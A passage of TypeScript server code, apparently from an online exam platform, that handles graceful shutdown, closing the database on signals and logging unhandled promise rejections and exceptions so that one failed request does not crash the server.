  stopReliability();
  clearInterval(autoSubmitTimer);
  clearInterval(geofenceSweepTimer);
  clearInterval(reminderTimer);
  clearInterval(digestTimer);
  clearInterval(reportTimer); // was previously missing from this list — a pre-existing gap, fixed in passing
  clearInterval(maintenanceWindowTimer);
  clearInterval(sessionPruneTimer);

  // Both the graceful path (server.close()'s callback, once every open
  // connection has drained) and the hard-cap timeout below must close the
  // database before exiting — a lingering keep-alive connection stalling
  // server.close() must never turn a polite SIGTERM into a de facto unclean
  // kill from our own code, which is exactly what has corrupted the embedded
  // database before (the old fallback here called process.exit() directly,
  // skipping db.close() entirely).
  let finished = false;
  const finish = async (exitCode: number) => {
    if (finished) return;
    finished = true;
    if (exitCode === 0 || db.backendKind() === "pglite") {
      try { await db.close(); } catch { /* ignore */ }
      await releaseInstanceLock();
    }
    process.exit(exitCode);
  };

  server.close(() => void finish(0));
  // Hard cap so a hung connection can't block forever.
  setTimeout(() => void finish(1), 10_000).unref();
}
stopOnLockLoss = () => void shutdown("PostgreSQL instance lock lost");
process.on("SIGTERM", () => void shutdown("SIGTERM"));
process.on("SIGINT", () => void shutdown("SIGINT"));

// Express 4 does not catch a rejected promise thrown out of an `async (req, res) => {...}`
// route handler — with no listener here, Node's default is to crash the whole process on
// any single such rejection (default since Node 15), taking down every concurrent user at
// once and, worse, risking exactly the kind of mid-write kill that has corrupted the
// embedded database before. Logging and continuing keeps the other ~100 concurrent exam
// sessions alive at the cost of that one request failing to respond (the client sees a
// timeout, not the whole platform going down). This is a deliberate trade-off for a pure-JS
// server with no native addons in the request path — not a guarantee the process state is
// always pristine afterward, just a strong bias toward "keep serving everyone else."
process.on("unhandledRejection", (reason) => {
  logger.error({ err: reason }, "unhandled promise rejection — request likely failed, server staying up");
});
process.on("uncaughtException", (err) => {
  logger.error({ err }, "uncaught exception — request likely failed, server staying up");
});
